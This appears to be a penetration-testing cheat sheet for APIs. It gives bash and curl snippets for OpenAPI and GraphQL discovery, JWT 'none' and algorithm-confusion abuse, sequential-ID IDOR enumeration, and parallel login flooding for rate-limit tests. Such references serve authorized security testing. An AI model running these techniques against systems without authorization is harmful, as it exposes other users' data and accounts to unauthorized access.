# API Security

## API Recon Checklist

```bash
# Swagger/OpenAPI discovery
for path in /swagger.json /openapi.json /api-docs /v1/swagger.json /swagger-ui.html /api/swagger.json /docs; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com$path")
  [ "$code" = "200" ] && echo "[+] $path"
done

# GraphQL introspection
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name type{name}}}}}"}'

# GraphQL field suggestion (when introspection disabled)
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__type(name:\"User\"){name}}"}'
```

## JWT Abuse

```bash
# Decode
echo "TOKEN" | cut -d. -f1 | base64 -d 2>/dev/null | jq .
echo "TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# none algorithm
# Header: {"alg":"none"}
# Remove signature, keep header.payload.

# Algorithm confusion (RS256 -> HS256)
# Sign with public key as HMAC secret
```

## BOLA / IDOR

```bash
# Sequential ID test
for i in $(seq 1 100); do
  curl -s -o /dev/null -w "%{http_code} /api/users/$i\n" \
    -H "Authorization: Bearer $TOKEN" \
    "https://target.com/api/users/$i"
done

# UUID enumeration
# Check if UUIDs are predictable or sequential
```

## Rate Limit Testing

```bash
# Rapid fire
for i in $(seq 1 50); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST https://target.com/api/login \
    -d "user=test&pass=test" &
done
wait
```